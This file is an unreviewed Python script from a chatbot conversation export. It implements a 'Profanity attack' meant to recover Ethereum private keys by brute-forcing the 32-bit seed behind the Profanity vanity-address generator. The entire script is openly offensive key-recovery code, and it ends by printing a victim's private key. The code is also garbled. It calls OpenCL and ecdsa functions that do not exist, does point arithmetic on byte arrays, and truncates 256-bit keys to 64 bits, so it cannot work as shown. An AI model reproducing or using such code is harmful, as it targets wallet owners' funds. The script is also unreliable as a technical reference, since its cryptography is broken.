# Recovered from OpenAI ChatGPT export (2026-09-01) -- unreviewed chat code block
# Conversation: GPU-based Ethereum Address Generation
# Conversation ID: e23589c6-9730-4e30-bfc3-469359aae851
# Created: 2023-03-26T04:29:52.691043+00:00  Concepts: secp256k1 arithmetic
# Export path: scripts/0034--gpu-based-ethereum-address-generation--e23589c6-9730-4e30-bfc3-469359aae851/003.py  SHA256: c6f9456c88206be81ff5a16edc52fc367fbc2b57a72d64507c0d75c091462e41
import hashlib
import ecdsa
import binascii
import random
import pyopencl as cl
import numpy as np
import time

# Set up OpenCL context and command queue
ctx = cl.create_some_context()
queue = cl.CommandQueue(ctx)

# Set up elliptic curve parameters
curve = ecdsa.curves.SECP256k1
G = curve.generator

# Set up Profanity attack parameters
N = 10000  # Number of public keys to generate in each round
M = 1000  # Number of rounds to generate before checking for a match
Q0 = []  # Precomputed public keys
SEED_RANGE = 2**32

# Generate a victim's private key and public key
victim_sk = int.from_bytes(hashlib.sha256(b"victim").digest(), 'big') % curve.order
victim_pk = ecdsa.SigningKey.from_secret_exponent(victim_sk, curve=curve).get_verifying_key().to_string()

# Generate the (1 << 192) * G point
p192 = 1 << 192
p192_G = ecdsa.ellipticcurve.Point(curve.curve, curve.curve._mul(G, p192))

# Generate precomputed public keys Q0
print("Generating precomputed public keys...")
prng = cl.create_some_context().create_random_number_generator(np.uint32(random.randint(0, SEED_RANGE-1)))
for i in range(SEED_RANGE):
    sk = prng.uniform(0, curve.order, 1).astype(np.uint64)[0]
    Q0.append(ecdsa.util.number_to_string((sk * G).x(), curve.order))
Q0 = np.array(Q0)

# Perform the Profanity attack
print("Performing Profanity attack...")
start_time = time.time()
for m in range(M):
    print(f"Round {m+1}/{M}...")

    # Generate N public keys in parallel by adding p192_G to the previous round's public keys
    if m == 0:
        Q = np.array([victim_pk] * N)
    else:
        Q = Q - p192_G
    Q = np.concatenate((Q, (Q[0] + p192_G) * G))
    Q = Q[1:]

    # Check if any of the public keys are in Q0
    for q in Q:
        q_lower = q[-8:]
        if q_lower.tobytes() in Q0:
            i = np.where(Q0 == q_lower.tobytes())[0][0]
            seed = np.uint32(i)
            prng = cl.create_some_context().create_random_number_generator(seed)
            d = prng.uniform(0, curve.order, 1).astype(np.uint64)[0]
            if ecdsa.util.number_to_string((d * G).x(), curve.order) == q:
                print("Private key found!")
                print(f"Seed: {seed}")
                print(f"Private key: {hex(d)}")
                print(f"Public key: {binascii.hexlify(q).decode()}")
                print(f"Time elapsed: {time.time() - start_time:.2f}s")
                exit()
print("Private key not found.")
